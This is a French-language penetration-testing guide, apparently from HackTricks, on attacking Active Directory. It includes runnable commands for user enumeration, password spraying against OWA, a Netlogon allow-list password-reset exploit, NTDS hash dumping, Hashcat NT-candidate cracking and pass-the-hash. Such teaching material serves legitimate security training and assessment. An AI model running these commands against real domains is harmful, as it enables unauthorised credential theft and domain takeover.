# <span class="translation-source-anchor" id="active-directory-methodology"></span>Méthodologie Active Directory

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-overview"></span>Vue d’ensemble

**Active Directory** est une technologie fondamentale qui permet aux **administrateurs réseau** de créer et de gérer efficacement les **domaines**, les **utilisateurs** et les **objets** d’un réseau. Conçu pour évoluer, il permet d’organiser un grand nombre d’utilisateurs en **groupes** et **sous-groupes** faciles à gérer, tout en contrôlant les **droits d’accès** à différents niveaux.

La structure d’**Active Directory** comprend trois couches principales : les **domaines**, les **arbres** et les **forêts**. Un **domaine** englobe un ensemble d’objets, tels que des **utilisateurs** ou des **appareils**, qui partagent une base de données commune. Les **arbres** regroupent ces domaines, reliés par une structure commune, et une **forêt** désigne l’ensemble de plusieurs arbres, reliés par des **relations d’approbation**, qui forment la couche supérieure de la structure organisationnelle. Des **droits d’accès** et de **communication** spécifiques peuvent être définis à chacun de ces niveaux.

Les concepts clés d’**Active Directory** comprennent :

1. **Annuaire** – Regroupe toutes les informations relatives aux objets Active Directory.
2. **Objet** – Désigne les entités de l’annuaire, notamment les **utilisateurs**, les **groupes** ou les **dossiers partagés**.
3. **Domaine** – Sert de conteneur aux objets de l’annuaire. Plusieurs domaines peuvent coexister au sein d’une **forêt**, chacun conservant sa propre collection d’objets.
4. **Arbre** – Regroupement de domaines qui partagent un domaine racine commun.
5. **Forêt** – Niveau le plus élevé de la structure organisationnelle d’Active Directory, composé de plusieurs arbres entre lesquels existent des **relations d’approbation** .

**Active Directory Domain Services (AD DS)** regroupe différents services essentiels à la gestion centralisée et à la communication au sein d’un réseau. Ces services comprennent :

1. **Services de domaine** – Centralisent le stockage des données et gèrent les interactions entre les **utilisateurs** et les **domaines**, notamment les fonctionnalités d’**authentification** et de **recherche** .
2. **Services de certificats** – Supervisent la création, la distribution et la gestion des **certificats numériques** sécurisés.
3. **Services d’annuaire léger** – Prennent en charge les applications utilisant un annuaire au moyen du **protocole LDAP**.
4. **Services de fédération d’annuaires** – Permettent l’**authentification unique** des utilisateurs dans plusieurs applications web au cours d’une même session.
5. **Gestion des droits** – Contribue à protéger les œuvres protégées par le droit d’auteur en réglementant leur distribution et leur utilisation non autorisées.
6. **Service DNS** – Essentiel à la résolution des **noms de domaine**.

Pour une explication plus détaillée, consultez : [**TechTerms - Définition d’Active Directory**](https://techterms.com/definition/active_directory)

### <span class="translation-source-anchor" id="kerberos-authentication"></span>**Authentification Kerberos**

Pour apprendre à **attaquer un AD** , vous devez **bien comprendre** le **processus d’authentification Kerberos**.\
[**Lisez cette page si vous ne savez toujours pas comment cela fonctionne.**](kerberos-authentication.md)

## <span class="translation-source-anchor" id="cheat-sheet"></span>Aide-mémoire

Vous pouvez emporter beaucoup de choses sur [https://wadcoms.github.io/](https://wadcoms.github.io) pour avoir rapidement un aperçu des commandes que vous pouvez exécuter afin d’énumérer/exploiter un AD.

> [!WARNING]
> La communication Kerberos **nécessite généralement un nom de domaine complet (FQDN)** afin que le client puisse obtenir un ticket pour le SPN approprié. L’accès à une machine par son adresse IP utilise souvent NTLM plutôt que Kerberos.

## <span class="translation-source-anchor" id="recon-active-directory-no-credssessions"></span>Reconnaissance Active Directory (sans identifiants ni sessions)

Si vous avez simplement accès à un environnement AD, mais que vous ne disposez d’aucun identifiant ni d’aucune session, vous pouvez :

- **Tester le réseau :**
  - Analyser le réseau, repérer les machines et les ports ouverts, puis tenter d’**exploiter les vulnérabilités** ou d’**extraire des identifiants** de ces machines (par exemple, [les imprimantes peuvent être des cibles très intéressantes](ad-information-in-printers.md)).
  - L’énumération du DNS peut révéler des informations sur des serveurs clés du domaine, tels que les serveurs web, les imprimantes, les partages, les VPN, les serveurs multimédias, etc.
    - `gobuster dns -d domain.local -t 25 -w /opt/Seclist/Discovery/DNS/subdomain-top2000.txt`
  - Consultez la [**méthodologie générale de test d’intrusion**](../../generic-methodologies-and-resources/pentesting-methodology.md) pour en savoir plus sur la marche à suivre.
- **Vérifier si les services SMB autorisent l’accès nul ou l’accès invité** (cela ne fonctionnera pas sur les versions modernes de Windows) :
  - `enum4linux -a -u "" -p "" <DC IP> && enum4linux -a -u "guest" -p "" <DC IP>`
  - `smbmap -u "" -p "" -P 445 -H <DC IP> && smbmap -u "guest" -p "" -P 445 -H <DC IP>`
  - `smbclient -U '%' -L //<DC IP> && smbclient -U 'guest%' -L //`
  - Un guide plus détaillé sur l’énumération d’un serveur SMB est disponible ici :


{{#ref}}
../../network-services-pentesting/pentesting-smb/
{{#endref}}

- **Énumérer LDAP**
  - `nmap -n -sV --script "ldap* and not brute" -p 389 <DC IP>`
  - Un guide plus détaillé sur l’énumération LDAP est disponible ici (accordez une **attention particulière à l’accès anonyme**) :


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}

- **Empoisonner le réseau**
  - Récupérer des identifiants en [**usurpant des services avec Responder**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md)
  - Accéder à un hôte en [**exploitant l’attaque par relais**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack)
  - Récupérer des identifiants en **exposant** de [**faux services UPnP avec evil-S**](../../network-services-pentesting/1900-udp-ssdp-upnp-spoofing.md)[**SDP**](https://medium.com/@nickvangilder/exploiting-multifunction-printers-during-a-penetration-test-engagement-28d3840d8856)
- [**OSINT**](https://book.hacktricks.wiki/en/generic-methodologies-and-resources/external-recon-methodology/index.html) :
  - Extraire des noms d’utilisateur et des noms à partir de documents internes, des réseaux sociaux et des services (principalement web) au sein des environnements du domaine, ainsi que des sources accessibles au public.
  - Si vous trouvez les noms complets des employés de l’entreprise, vous pouvez essayer différentes **conventions de noms d’utilisateur AD (**[**lisez ceci**](https://activedirectorypro.com/active-directory-user-naming-convention/)). Les conventions les plus courantes sont : _PrénomNom_, _Prénom.Nom_, _PréNom_ (3 lettres de chaque), _Pré.Nom_, _INom_, _I.Nom_, _NomPrénom_, _Nom.Prénom_, _NomI_, _Nom.I_, 3 _lettres aléatoires et 3 chiffres aléatoires_ (abc123).
  - Tools:
    - [w0Tx/generate-ad-username](https://github.com/w0Tx/generate-ad-username)
    - [urbanadventurer/username-anarchy](https://github.com/urbanadventurer/username-anarchy)

### <span class="translation-source-anchor" id="user-enumeration"></span>Énumération des utilisateurs

- **Énumération SMB/LDAP anonyme :** consultez les pages [**test d’intrusion SMB**](../../network-services-pentesting/pentesting-smb/index.html) et [**test d’intrusion LDAP**](../../network-services-pentesting/pentesting-ldap.md).
- **Énumération avec Kerbrute** : lorsqu’un **nom d’utilisateur invalide est demandé** , le serveur répond avec le code d’erreur **Kerberos** _KRB5KDC_ERR_C_PRINCIPAL_UNKNOWN_, ce qui permet de déterminer que le nom d’utilisateur est invalide. Les **noms d’utilisateur valides** provoquent soit une réponse **TGT dans un AS-REP** , soit l’erreur _KRB5KDC_ERR_PREAUTH_REQUIRED_, indiquant que l’utilisateur doit effectuer une préauthentification.
- **Absence d’authentification auprès de MS-NRPC** : utilisation du niveau d’authentification 1 (aucune authentification) sur l’interface MS-NRPC (Netlogon) des contrôleurs de domaine. Cette méthode appelle la fonction `DsrGetDcNameEx2` après la liaison à l’interface MS-NRPC afin de vérifier si l’utilisateur ou l’ordinateur existe, sans aucun identifiant. L’outil [NauthNRPC](https://github.com/sud0Ru/NauthNRPC) implémente ce type d’énumération. La recherche est disponible [ici](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)<sup>[[11]](#references)</sup>

```bash
./kerbrute_linux_amd64 userenum -d lab.ropnop.com --dc 10.10.10.10 usernames.txt #From https://github.com/ropnop/kerbrute/releases

nmap -p 88 --script=krb5-enum-users --script-args="krb5-enum-users.realm='DOMAIN'" <IP>
Nmap -p 88 --script=krb5-enum-users --script-args krb5-enum-users.realm='<domain>',userdb=/root/Desktop/usernames.txt <IP>

msf> use auxiliary/gather/kerberos_enumusers

crackmapexec smb dominio.es  -u '' -p '' --users | awk '{print $4}' | uniq
python3 nauth.py -t target -u users_file.txt #From https://github.com/sud0Ru/NauthNRPC
```

- **Serveur OWA (Outlook Web Access)**

Si vous avez trouvé l’un de ces serveurs sur le réseau, vous pouvez également y **effectuer une énumération des utilisateurs**. Vous pouvez, par exemple, utiliser l’outil [**MailSniper**](https://github.com/dafthack/MailSniper) :

```bash
ipmo C:\Tools\MailSniper\MailSniper.ps1
# Get info about the domain
Invoke-DomainHarvestOWA -ExchHostname [ip]
# Enumerate valid users from a list of potential usernames
Invoke-UsernameHarvestOWA -ExchHostname [ip] -Domain [domain] -UserList .\possible-usernames.txt -OutFile valid.txt
# Password spraying
Invoke-PasswordSprayOWA -ExchHostname [ip] -UserList .\valid.txt -Password Summer2021
# Get addresses list from the compromised mail
Get-GlobalAddressList -ExchHostname [ip] -UserName [domain]\[username] -Password Summer2021 -OutFile gal.txt
```

> [!WARNING]
> Vous trouverez des listes de noms d’utilisateur dans [**ce dépôt GitHub**](https://github.com/danielmiessler/SecLists/tree/master/Usernames/Names) et dans celui-ci ([**statistically-likely-usernames**](https://github.com/insidetrust/statistically-likely-usernames)).
>
> Cependant, vous devriez disposer du **nom des personnes travaillant dans l’entreprise** grâce à l’étape de reconnaissance que vous devriez avoir effectuée au préalable. Avec le prénom et le nom, vous pourriez utiliser le script [**namemash.py**](https://gist.github.com/superkojiman/11076951) pour générer des noms d’utilisateur potentiellement valides.

### <span class="translation-source-anchor" id="netlogon-vulnerable-channel-allow-list-abuse-onelogon"></span>Abus de la liste d’autorisation des canaux vulnérables Netlogon (Onelogon)

Même après l’application du correctif **Zerologon** sur le contrôleur de domaine, les comptes explicitement ajoutés à la liste d’autorisation peuvent toujours être exposés au **comportement hérité/vulnérable des canaux sécurisés Netlogon**. La configuration à risque correspond à la GPO **`Domain controller: Allow vulnerable Netlogon secure channel connections`** ou à la valeur de registre correspondante **`HKLM\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters\VulnerableChannelAllowList`**.

Cette valeur est un **descripteur de sécurité SDDL** (voir [Descripteurs de sécurité](security-descriptors.md)). Tout compte ou groupe auquel est accordée l’ACE appropriée dans la DACL peut être ciblé. Par exemple, `O:BAG:BAD:(A;;RC;;;WD)` ajoute de fait **Tout le monde** à la liste d’autorisation.

Déroulement pratique pour l’opérateur :

1. **Identifiez les principaux autorisés** en vérifiant à la fois **SYSVOL/GPO** et le **registre du contrôleur de domaine en activité**.
2. **Résolvez les SID** trouvés dans le SDDL pour identifier les utilisateurs/ordinateurs AD correspondants et donnez la priorité aux **comptes machine des contrôleurs de domaine**, aux **comptes d’approbation** et aux autres machines privilégiées.
3. Tentez à plusieurs reprises de vous authentifier via **MS-NRPC / Netlogon** avec le compte figurant sur la liste d’autorisation.
4. Après une tentative réussie, exploitez la **fonction de définition du mot de passe Netlogon** pour réinitialiser le mot de passe du compte ciblé (le PoC public le définit sur une chaîne vide).<sup>[[9]](#references)[[10]](#references)</sup>

Exemples rapides de triage / de laboratoire issus de l’artefact public :

```bash
# Enumerate allow-listed accounts (scanner requires privileged registry access on the DC)
poetry run scan --dc-ip <DC_IP> --username <USER> --password <PASSWORD>

# Meet-in-the-middle attack against an allow-listed account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>'

# Faster 24-bit brute force when you control another computer account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>' \
  --comp-username '<COMP_ACCOUNT>' --comp-pass '<COMP_PASSWORD>'
```

Notes:

- Le **scanner** est utile, car la liste d’autorisation effective peut se trouver dans **SYSVOL**, dans le **registre**, ou dans les deux.
- Le chemin d’exploitation lui-même est important, car il **ne nécessite pas de privilèges d’administrateur du domaine** une fois qu’un compte vulnérable a été identifié.
- La compromission d’un **compte machine de contrôleur de domaine** , tel que `DC$`, est particulièrement dangereuse, car la réinitialisation de ce mot de passe peut directement ouvrir la voie à une **prise de contrôle d’AD** plus étendue.
- La **faisabilité de la force brute** dépend du mode : l’artefact public décrit une approche par rencontre au milieu, une force brute sur **24 bits** lorsqu’un autre compte machine est disponible, ainsi que des variantes plus lentes sur **32 bits** .

Notes de détection et de renforcement de la sécurité :

- Auditez la stratégie de liste d’autorisation et supprimez tout élément autre que les exceptions temporaires de compatibilité explicitement nécessaires.
- Surveillez les événements **Système** des DC **5827/5828/5829/5830/5831** afin de détecter les connexions Netlogon vulnérables refusées, repérées ou explicitement autorisées par la stratégie.
- Considérez les comptes de `VulnerableChannelAllowList` comme présentant un **risque élevé** jusqu’à la suppression de la dépendance héritée.

### <span class="translation-source-anchor" id="knowing-one-or-several-usernames"></span>Connaître un ou plusieurs noms d’utilisateur

Bon, vous savez donc déjà que vous avez un nom d’utilisateur valide, mais aucun mot de passe… Essayez alors :

- [**ASREPRoast**](asreproast.md) : si un utilisateur **ne possède pas** l’attribut _DONT_REQ_PREAUTH_ , vous pouvez **demander un message AS_REP** pour cet utilisateur ; celui-ci contiendra des données chiffrées à l’aide d’une dérivation du mot de passe de l’utilisateur.
- [**Password Spraying**](password-spraying.md) : essayons les **mots de passe les plus courants** avec chacun des utilisateurs découverts ; peut-être que certains utilisent un mot de passe faible (gardez à l’esprit la stratégie de mots de passe!).
  - Notez que vous pouvez également **tester des attaques par pulvérisation sur les serveurs OWA** pour tenter d’accéder aux serveurs de messagerie des utilisateurs.


{{#ref}}
password-spraying.md
{{#endref}}

### <span class="translation-source-anchor" id="llmnrnbt-ns-poisoning"></span>Empoisonnement LLMNR/NBT-NS

Vous pourriez **obtenir** des **hachages** de défi à casser en **empoisonnant** certains protocoles du **réseau** :


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>Relais NTLM

L’énumération d’Active Directory fournit des noms d’utilisateur, des identifiants de messagerie et des conventions de nommage, des hôtes candidats ainsi que des services susceptibles d’être amenés à s’authentifier. Utilisez ces informations pour repérer les [**attaques par relais**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack) NTLM viables et les chemins d’accès potentiels à l’environnement AD.

### <span class="translation-source-anchor" id="netexec-workspace-driven-recon--relay-posture-checks"></span>Reconnaissance et vérifications de la posture de relais avec les espaces de travail NetExec

- Utilisez les **espaces de travail `nxcdb`** pour conserver l’état de reconnaissance AD de chaque mission : `workspace create <name>` crée des bases de données SQLite distinctes pour chaque protocole sous `~/.nxc/workspaces/<name>` (smb/mssql/winrm/ldap/etc.). Changez de vue avec `proto smb|mssql|winrm` et affichez les secrets collectés avec `creds`. Supprimez manuellement les données sensibles une fois l’opération terminée : `rm -rf ~/.nxc/workspaces/<name>`.<sup>[[6]](#references)</sup>
- La découverte rapide du sous-réseau avec **`netexec smb <cidr>`** révèle le **domaine**, la **version du système d’exploitation**, les **exigences de signature SMB** et l’**authentification anonyme**. Les membres indiquant `(signing:False)` sont **vulnérables aux attaques par relais**, tandis que les contrôleurs de domaine exigent souvent la signature.
- Générez des **noms d’hôte dans /etc/hosts** directement à partir de la sortie de NetExec pour faciliter le ciblage :

```bash
netexec smb 10.2.10.0/24 --generate-hosts-file hosts
cat hosts /etc/hosts | sponge /etc/hosts
```

- Lorsque le **relais SMB vers le contrôleur de domaine est bloqué** par la signature, examinez tout de même la configuration de **LDAP** : `netexec ldap <dc>` indique `(signing:None)` / une liaison de canal faible. Un contrôleur de domaine qui exige la signature SMB mais où la signature LDAP est désactivée reste une cible viable de **relais vers LDAP** pour des attaques comme le **RBCD sans SPN**.

### <span class="translation-source-anchor" id="client-side-printer-credential-leaks--bulk-domain-credential-validation"></span>Fuites d’identifiants d’imprimante côté client → validation à grande échelle des identifiants du domaine

- Les interfaces Web d’imprimantes contiennent parfois **des mots de passe administrateur masqués dans le HTML**. L’affichage du code source ou les outils de développement peuvent révéler le texte en clair (p. ex. `<input value="<password>">`), permettant l’accès par authentification Basic aux dépôts de numérisation et d’impression.
- Les travaux d’impression récupérés peuvent contenir des **documents d’intégration en texte clair** avec des mots de passe propres à chaque utilisateur. Veillez à conserver les associations lors des tests :<sup>[[6]](#references)</sup>

```bash
cat IT_Procedures.txt | grep Username: | cut -d' ' -f2 > usernames
cat IT_Procedures.txt | grep Password: | cut -d' ' -f3 > passwords
netexec smb <dc> -u usernames -p passwords --no-bruteforce --continue-on-success
```

### <span class="translation-source-anchor" id="steal-ntlm-creds"></span>Vol d’identifiants NTLM

Si vous pouvez **accéder à d’autres PC ou partages** avec l’**utilisateur nul ou invité** , vous pouvez **déposer des fichiers** (comme un fichier SCF) qui, s’ils sont consultés d’une manière ou d’une autre, d**éclencheront une authentification NTLM contre vous** afin de pouvoir **voler** le **défi NTLM** pour le craquer :


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="hash-shucking--nt-candidate-attacks"></span>Attaques par extraction de hachages et par candidats NT

L’**extraction de hachages** consiste à considérer chaque hachage NT déjà en votre possession comme un mot de passe candidat pour d’autres formats plus lents dont le matériel de clé est directement dérivé du hachage NT. Au lieu de forcer par force brute de longues phrases secrètes dans des tickets Kerberos RC4, des défis NetNTLM ou des identifiants mis en cache, vous fournissez les hachages NT aux modes NT-candidate de Hashcat, qui vérifient la réutilisation des mots de passe sans jamais révéler le texte en clair. Cette méthode est particulièrement efficace après la compromission d’un domaine, lorsqu’il est possible de récupérer des milliers de hachages NT actuels et historiques.<sup>[[5]](#references)</sup>

Utilisez cette méthode lorsque :

- Vous disposez d’un ensemble de hachages NT provenant de DCSync, de vidages SAM/SECURITY ou de coffres d’identifiants, et devez tester leur réutilisation dans d’autres domaines/forêts.
- Vous capturez du matériel Kerberos basé sur RC4 (`$krb5tgs$23$`, `$krb5asrep$23$`), des réponses NetNTLM ou des blobs DCC/DCC2.
- Vous voulez rapidement prouver la réutilisation de longues phrases secrètes impossibles à craquer et pivoter immédiatement via Pass-the-Hash.

Cette technique **ne fonctionne pas** contre les types de chiffrement dont les clés ne sont pas le hachage NT (p. ex. Kerberos etype 17/18 AES). Si un domaine impose uniquement AES, vous devez revenir aux modes classiques de recherche de mots de passe.

#### <span class="translation-source-anchor" id="building-an-nt-hash-corpus"></span>Constituer un ensemble de hachages NT

- **DCSync/NTDS** – Utilisez `secretsdump.py` avec l’historique pour récupérer le plus grand ensemble possible de hachages NT (et leurs valeurs précédentes) :

  ```bash
  secretsdump.py <domain>/<user>@<dc_ip> -just-dc-ntlm -history -user-status -outputfile smoke_dump
  grep -i ':::' smoke_dump.ntds | awk -F: '{print $4}' | sort -u > nt_candidates.txt
  ```

  Les entrées d’historique élargissent considérablement l’ensemble des candidats, car Microsoft peut stocker jusqu’à 24 anciens hachages par compte. Pour découvrir d’autres méthodes de récupération des secrets NTDS, consultez :

{{#ref}}
dcsync.md
{{#endref}}

- **Vidages du cache des points de terminaison** – `nxc smb <ip> -u <local_admin> -p <password> --local-auth --lsa` (ou `lsadump::sam /patch` de Mimikatz) extrait les données SAM/SECURITY locales et les ouvertures de session de domaine mises en cache (DCC/DCC2). Dédupliquez ces hachages et ajoutez-les à la même liste `nt_candidates.txt`.
- **Suivre les métadonnées** – Conservez le nom d’utilisateur et le domaine associés à chaque hachage (même si la liste de mots ne contient que des valeurs hexadécimales). Les hachages correspondants vous indiquent immédiatement quel principal réutilise un mot de passe lorsque Hashcat affiche le candidat gagnant.
- Privilégiez les candidats provenant de la même forêt ou d’une forêt approuvée ; cela maximise les chances de correspondance lors de l’extraction.

#### <span class="translation-source-anchor" id="hashcat-nt-candidate-modes"></span>Modes NT-candidates de Hashcat

| Type de hachage                                | Mode de mot de passe | Mode NT-candidate |
| ---------------------------------------- | ------------- | ----------------- |
| Identifiants de domaine mis en cache (DCC)          | 1100          | 31500             |
| Identifiants de domaine mis en cache 2 (DCC2)       | 2100          | 31600             |
| NetNTLMv1 / NetNTLMv1+ESS                | 5500          | 27000             |
| NetNTLMv2                                | 5600          | 27100             |
| Préauthentification AS-REQ Kerberos 5 etype 23      | 7500          | _N/A_             |
| Réponse TGS Kerberos 5, type de chiffrement 23 (attaque Kerberoast) | 13100         | 35300             |
| Kerberos 5, type 23 AS-REP               | 18200         | 35400             |

Notes:

- Les entrées NT-candidates **doivent rester des hachages NT bruts de 32 caractères hexadécimaux**. Désactivez les moteurs de règles (pas de `-r`, pas de modes hybrides), car la transformation altère les éléments de clé candidate.
- Ces modes ne sont pas intrinsèquement plus rapides, mais l'espace de clés NTLM (~30 000 MH/s sur un M3 Max) est environ 100 fois plus rapide que celui de Kerberos RC4 (~300 MH/s). Tester une liste NT sélectionnée coûte bien moins cher que d'explorer tout l'espace des mots de passe dans le format lent.
- Utilisez toujours la **dernière version de Hashcat** (`git clone https://github.com/hashcat/hashcat && make install`), car les modes 31500/31600/35300/35400 ont été publiés récemment.<sup>[[7]](#references)</sup>
- Il n'existe actuellement aucun mode NT pour l'AS-REQ Pre-Auth, et les etypes AES (19600/19700) nécessitent le mot de passe en clair, car leurs clés sont dérivées au moyen de PBKDF2 à partir de mots de passe UTF-16LE, et non de hachages NT bruts.

#### <span class="translation-source-anchor" id="example--kerberoast-rc4-mode-35300"></span>Exemple – Kerberoast RC4 (mode 35300)

1. Capturez un TGS RC4 pour un SPN cible avec un utilisateur à faibles privilèges (consultez la page Kerberoast pour plus de détails) :

{{#ref}}
kerberoast.md
{{#endref}}

   ```bash
   GetUserSPNs.py -dc-ip <dc_ip> -request <domain>/<user> -outputfile roastable_TGS
   ```

2. Exploitez le ticket avec votre liste NT :

   ```bash
   hashcat -m 35300 roastable_TGS nt_candidates.txt
   ```

   Hashcat dérive la clé RC4 à partir de chaque NT candidate et valide le bloc `$krb5tgs$23$...`. Une correspondance confirme que le compte de service utilise l'un de vos hachages NT existants.

3. Enchaînez immédiatement avec PtH :

   ```bash
   nxc smb <dc_ip> -u roastable -H <matched_nt_hash>
   ```

   Vous pouvez éventuellement récupérer le texte en clair plus tard avec `hashcat -m 1000 <matched_hash> wordlists/` si nécessaire.

#### <span class="translation-source-anchor" id="example--cached-credentials-mode-31600"></span>Exemple – Identifiants en cache (mode 31600)

1. Videz les connexions mises en cache depuis un poste de travail compromis :

   ```bash
   nxc smb <host_ip> -u localadmin -p '<password>' --local-auth --lsa > lsa_dump.txt
   ```

2. Copiez la ligne DCC2 de l'utilisateur du domaine visé dans `dcc2_highpriv.txt`, puis exploitez-la :

   ```bash
   hashcat -m 31600 dcc2_highpriv.txt nt_candidates.txt
   ```

3. Une correspondance réussie révèle le hachage NT déjà présent dans votre liste, ce qui prouve que l’utilisateur mis en cache réutilise un mot de passe. Utilisez-le directement pour le PtH (`nxc smb <dc_ip> -u highpriv -H <hash>`) ou lancez une attaque par force brute en mode NTLM rapide pour retrouver le mot de passe en clair.

Le même processus s’applique aux réponses aux défis NetNTLM (`-m 27000/27100`) et à DCC (`-m 31500`). Dès qu’une correspondance est trouvée, vous pouvez lancer une attaque par relais, utiliser le PtH sur SMB/WMI/WinRM ou tenter à nouveau de casser le hachage NT hors ligne avec des masques ou des règles.



## <span class="translation-source-anchor" id="enumerating-active-directory-with-credentialssession"></span>Énumération d’Active Directory AVEC des identifiants ou une session

Pour cette phase, vous devez avoir **compromis les identifiants ou une session d’un compte de domaine valide.** Si vous disposez d’identifiants valides ou d’un shell en tant qu’utilisateur du domaine, **n’oubliez pas que les options présentées précédemment restent possibles pour compromettre d’autres utilisateurs**.

Avant de commencer l’énumération authentifiée, comprenez le **problème du double saut Kerberos**.


{{#ref}}
kerberos-double-hop-problem.md
{{#endref}}

### <span class="translation-source-anchor" id="enumeration"></span>Énumération

La compromission d’un compte constitue une **étape majeure dans l’évaluation du domaine**, car elle permet une **énumération authentifiée d’Active Directory** :

Concernant [**ASREPRoast**](asreproast.md), vous pouvez désormais trouver tous les utilisateurs potentiellement vulnérables, et concernant [**Password Spraying**](password-spraying.md), vous pouvez obtenir une **liste de tous les noms d’utilisateur** et essayer le mot de passe du compte compromis, des mots de passe vides et de nouveaux mots de passe prometteurs.

- Vous pouvez utiliser [**l’invite de commandes pour effectuer une reconnaissance de base**](../basic-cmd-for-pentesters.md#domain-info)
- Vous pouvez également utiliser [**PowerShell pour la reconnaissance**](../basic-powershell-for-pentesters/index.html), ce qui sera plus discret.
- Vous pouvez aussi [**utiliser PowerView**](../basic-powershell-for-pentesters/powerview.md) pour extraire des informations plus détaillées.
- Un autre excellent outil de reconnaissance dans Active Directory est [**BloodHound**](bloodhound.md). Il est **peu discret** (selon les méthodes de collecte utilisées), mais **si cela ne vous préoccupe pas** , essayez-le sans hésiter. Trouvez les utilisateurs autorisés à se connecter par RDP, les chemins vers d’autres groupes, etc.
  - **Autres outils automatisés d’énumération d’AD :** [**AD Explorer**](bloodhound.md#ad-explorer), [**ADRecon**](bloodhound.md#adrecon), [**Group3r**](bloodhound.md#group3r), [**PingCastle**](bloodhound.md#pingcastle).
- les [**enregistrements DNS d’AD**](ad-dns-records.md), car ils peuvent contenir des informations intéressantes.
- Un **outil doté d’une interface graphique** que vous pouvez utiliser pour énumérer l’annuaire est **AdExplorer.exe** , de la suite **SysInternal** .
- Vous pouvez également rechercher des identifiants dans la base de données LDAP avec **ldapsearch** , dans les champs _userPassword_ et _unixUserPassword_, voire dans les notes _description_ et _info_ des utilisateurs. Un texte ressemblant à un mot de passe, sans étiquette, dans _info_ n’est qu’un candidat : vérifiez séparément sa fonction et sa validité, et n’incluez pas le contenu des notes dans les résultats d’énumération courante. Consultez [Mot de passe dans le commentaire d’un utilisateur AD sur PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Active%20Directory%20Attack.md#password-in-ad-user-comment) pour découvrir d’autres méthodes.
- Examinez les scripts **accessibles** d’ouverture de session du domaine et de mappage des lecteurs dans `\\<dc>\NETLOGON` ou `\\<dc>\SYSVOL\<domain>\scripts` lorsque vous y êtes autorisé. [Microsoft documente](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/netlogon-share-not-present-after-install-ad-ds-on-full-read-only-domain-controller) le rôle du partage NETLOGON en tant que répertoire de scripts. Commencez par lister les noms, puis examinez uniquement les scripts pertinents et lisibles, dans la limite d’une taille définie ; ne videz pas le contenu de tout un partage et n’affichez pas les valeurs d’identifiants lors de l’énumération courante. Un appel PowerShell à [`ConvertTo-SecureString -AsPlainText`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertto-securestring) ne **protège pas** un mot de passe littéral stocké dans le script. L’appel à lui seul ne prouve pas qu’un secret est codé en dur : retracez sa véritable entrée, puis vérifiez séparément le compte, la validité des identifiants et les privilèges. Un script de domaine examine les partages à distance ; il est distinct de l’énumération de l’hôte local.
- Si vous utilisez **Linux**, vous pouvez également énumérer le domaine avec [**pywerview**](https://github.com/the-useless-one/pywerview).
- Vous pouvez également essayer des outils automatisés tels que :
  - [**tomcarver16/ADSearch**](https://github.com/tomcarver16/ADSearch)
  - [**61106960/adPEAS**](https://github.com/61106960/adPEAS)
- **Extraire tous les utilisateurs du domaine**

  Il est très facile d’obtenir tous les noms d’utilisateur du domaine depuis Windows (`net user /domain` ,`Get-DomainUser` ou `wmic useraccount get name,sid`). Sous Linux, vous pouvez utiliser : `GetADUsers.py -all -dc-ip 10.10.10.110 domain.com/username` ou `enum4linux -a -u "user" -p "password" <DC IP>`

> Même si cette section sur l’énumération semble courte, c’est la partie la plus importante de toutes. Consultez les liens (principalement ceux sur cmd, PowerShell, PowerView et BloodHound), apprenez à énumérer un domaine et entraînez-vous jusqu’à être à l’aise. Lors d’une évaluation, ce sera le moment clé pour trouver comment accéder au rôle DA ou décider qu’il n’y a rien à faire.

### <span class="translation-source-anchor" id="predictable-pre-created-computer-accounts---gmsa-password-access"></span>Comptes d’ordinateur précréés prévisibles -> accès au mot de passe gMSA

Les comptes d’ordinateur créés à l’avance pour les jonctions avec des systèmes anciens peuvent conserver un mot de passe initial prévisible. Le module `pre2k` de NetExec repère la valeur caractéristique `userAccountControl` `4128` (`WORKSTATION_TRUST_ACCOUNT | PASSWD_NOTREQD`) et tente d’obtenir un TGT Kerberos avec les 14 premiers caractères du nom d’ordinateur en minuscules, sans le `$` final. Considérez cette valeur UAC comme un critère de sélection de candidats, plutôt que de supposer que l’appartenance à **Pre-Windows 2000 Compatible Access** prouve à elle seule que le mot de passe est faible.<sup>[[18]](#references)[[20]](#references)</sup>

Utilisez l’énumération LDAP authentifiée pour tester les candidats et enregistrer les TGT obtenus. `ALL=True` étend les tests au-delà des objets correspondant au filtre `4128` par défaut.<sup>[[18]](#references)</sup>

```bash
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k -o ALL=True

# Validate a candidate explicitly with Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k
```

L’échec d’une liaison par défaut/NTLM ne **réfute pas** cette constatation : testez avec `-k`, un FQDN qui se résout en l’adresse du DC et une horloge synchronisée avec le KDC. Les exécutions réussies du module écrivent les listes de candidats et les caches ccaches obtenus dans `~/.nxc/modules/pre2k/`.<sup>[[18]](#references)[[20]](#references)</sup>

